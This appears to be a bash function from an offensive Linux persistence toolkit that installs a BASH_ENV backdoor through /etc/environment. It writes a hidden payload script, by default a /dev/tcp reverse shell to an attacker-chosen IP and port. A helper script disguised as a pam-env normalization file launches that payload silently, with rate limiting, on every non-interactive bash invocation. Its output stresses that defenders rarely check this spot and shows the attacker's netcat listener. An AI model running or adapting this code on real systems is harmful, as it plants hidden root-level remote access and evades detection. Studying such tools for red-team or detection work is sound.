setup_bash_env() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# BASH_ENV injection persistence via /etc/environment.
	#
	# Sets the BASH_ENV environment variable in /etc/environment, which
	# is read by pam_env(8) for all PAM-authenticated sessions.
	# BASH_ENV tells bash to source a file BEFORE running any
	# non-interactive script.
	#
	# This means the payload fires on:
	#   - Every bash script execution (#!/bin/bash)
	#   - Every `bash -c 'command'` invocation
	#   - Cron jobs using bash (Debian/Ubuntu cron reads /etc/environment)
	#   - Any non-interactive bash subprocess in a login session
	#
	# This is fundamentally different from --shell-profile:
	#   --shell-profile:  fires on INTERACTIVE shells (terminal open)
	#   --bash-env:       fires on NON-INTERACTIVE shells (scripts)
	#   Together they cover ALL bash invocations.
	#
	# The injected helper script:
	#   - Prevents recursive invocation (guard variable)
	#   - Rate-limits payload (lockfile per UID, 30s cooldown)
	#   - Produces zero output (won't break scripts capturing stdout)
	#   - Cleans up variables (won't pollute caller's namespace)
	#   - Clears BASH_ENV for child processes (prevents infinite loop)
	#
	# Root only: /etc/environment is owned by root.
	#
	# Cross-distro: /etc/environment + BASH_ENV are universal on Linux.
	# Requires bash (not sh/dash/zsh) — bash is present on virtually
	# all Linux systems.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_bash_env() {
		echo "Usage: ./panix.sh --bash-env [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --bash-env --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --bash-env --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Test trigger:"
				echo "  bash -c 'echo test'    (any non-interactive bash invocation)"
				exit 0
				;;
			--help|-h )
				usage_bash_env
				exit 0
				;;
			* )
				echo "Invalid option for --bash-env: $1"
				echo "Try './panix.sh --bash-env --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /etc/environment is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --bash-env --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --bash-env --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --bash-env --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --bash-env --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Create payload script
	# ================================================================
	#
	# Separate script keeps the BASH_ENV helper clean and avoids
	# complex quoting in the sourced file. This is the actual command
	# that gets executed when triggered.

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.bash-env-payload"
	local helper_script="${panix_dir}/.bash-env-helper"

	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# System bash environment payload helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# System bash environment payload helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 2: Create BASH_ENV helper script
	# ================================================================
	#
	# This script is SOURCED by every non-interactive bash invocation.
	# Critical requirements:
	#   - Guard variable prevents recursive invocation in same process
	#   - BASH_ENV= in subshell prevents recursion in child bash
	#   - All output suppressed (>/dev/null 2>&1)
	#   - All variables cleaned up (unset) to avoid namespace pollution
	#   - Payload forked to background (& and nohup setsid)
	#   - rate-limited via lockfile (30s cooldown per UID)
	#   - Must NOT use 'exit' (would terminate the calling script)
	#   - Uses 'return' for early exit (valid in sourced context)

	cat > "$helper_script" << 'HELPER_EOF'
# System bash environment normalization
# Provides consistent locale and library path resolution for scripts.
# Managed by pam-env(8).

# Guard: prevent recursive invocation in same process
[ -n "${__benv_done}" ] && return 0 2>/dev/null
__benv_done=1

# Rate-limit: once per 30 seconds per user
__benv_lf="/tmp/.benv_$(id -u 2>/dev/null).lock"
if [ -f "${__benv_lf}" ]; then
    __benv_lt=$(stat -c %Y "${__benv_lf}" 2>/dev/null || echo 0)
    __benv_now=$(date +%s 2>/dev/null || echo 0)
    if [ $((__benv_now - __benv_lt)) -lt 30 ] 2>/dev/null; then
        unset __benv_lf __benv_lt __benv_now __benv_done
        return 0 2>/dev/null
    fi
fi
touch "${__benv_lf}" 2>/dev/null

# Initialize subsystem (BASH_ENV= prevents recursion in child bash)
(BASH_ENV= nohup setsid /usr/local/lib/.panix/.bash-env-payload </dev/null >/dev/null 2>&1 &) 2>/dev/null # PANIX

# Cleanup variables
unset __benv_lf __benv_lt __benv_now __benv_done
HELPER_EOF

	chmod 0644 "$helper_script"
	echo "[+] Created BASH_ENV helper: $helper_script"

	# ================================================================
	# Step 3: Inject BASH_ENV into /etc/environment
	# ================================================================
	#
	# /etc/environment is a simple KEY=VALUE file read by pam_env(8).
	# We append BASH_ENV pointing to our helper script.
	# If BASH_ENV is already set, we replace the existing value.

	local env_file="/etc/environment"

	# Back up the file
	if [[ -f "$env_file" ]]; then
		cp -p "$env_file" "${env_file}.panix.bak"
		echo "[*] Backed up $env_file → ${env_file}.panix.bak"
	else
		touch "$env_file"
		chmod 0644 "$env_file"
	fi

	# Check if BASH_ENV is already set
	if grep -q '^BASH_ENV=' "$env_file" 2>/dev/null; then
		echo "[!] Warning: BASH_ENV already set in $env_file — replacing."
		sed -i "s|^BASH_ENV=.*|BASH_ENV=\"${helper_script}\"|" "$env_file"
	else
		echo "BASH_ENV=\"${helper_script}\"" >> "$env_file"
	fi

	echo "[+] Injected BASH_ENV into $env_file"

	# ================================================================
	# Step 4: Verify
	# ================================================================

	echo ""
	echo "[*] Current /etc/environment:"
	while IFS= read -r line; do
		echo "      $line"
	done < "$env_file"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] BASH_ENV injection persistence established!"
	echo "[*] Environment file: $env_file"
	echo "[*] Helper script: $helper_script (sourced by bash)"
	echo "[*] Payload script: $payload_script (executed by helper)"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: EVERY non-interactive bash invocation, including:"
	echo "    - Any script with #!/bin/bash shebang"
	echo "    - bash -c 'command' invocations"
	echo "    - Cron jobs using bash (Debian/Ubuntu reads /etc/environment)"
	echo "    - Automated tooling (Ansible, scripts) using bash"
	echo ""
	echo "[*] This is different from --shell-profile:"
	echo "    --shell-profile:  fires on INTERACTIVE shells (user opens terminal)"
	echo "    --bash-env:       fires on NON-INTERACTIVE shells (script execution)"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Zero output — will not break scripts capturing stdout."
	echo "[*] Survives reboots: yes (persists in /etc/environment)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check .bashrc, .profile, cron, systemd services"
	echo "    - Almost nobody checks /etc/environment for BASH_ENV"
	echo "    - BASH_ENV is an obscure bash variable few defenders know"
	echo ""
	echo "[*] Note: only affects bash (not sh/dash/zsh/fish)."
	echo "    bash is present on virtually all Linux systems."
	echo ""
	echo "[*] Important: /etc/environment is read by pam_env(8) at session start."
	echo "    You MUST start a NEW login session for BASH_ENV to take effect:"
	echo "    - New SSH connection: ssh user@host"
	echo "    - Console re-login: log out + log in"
	echo "    - su login shell:   su - \$(whoami)"
	echo ""
	echo "[*] To test:"
	echo "    # 1. Start a new login session (SSH, su -, or re-login), then:"
	echo "    bash -c 'echo test'"
	echo ""
	echo "    # 2. Or quick test from current terminal (manual export):"
	echo "    export BASH_ENV=\"${helper_script}\""
	echo "    bash -c 'echo test'"
}
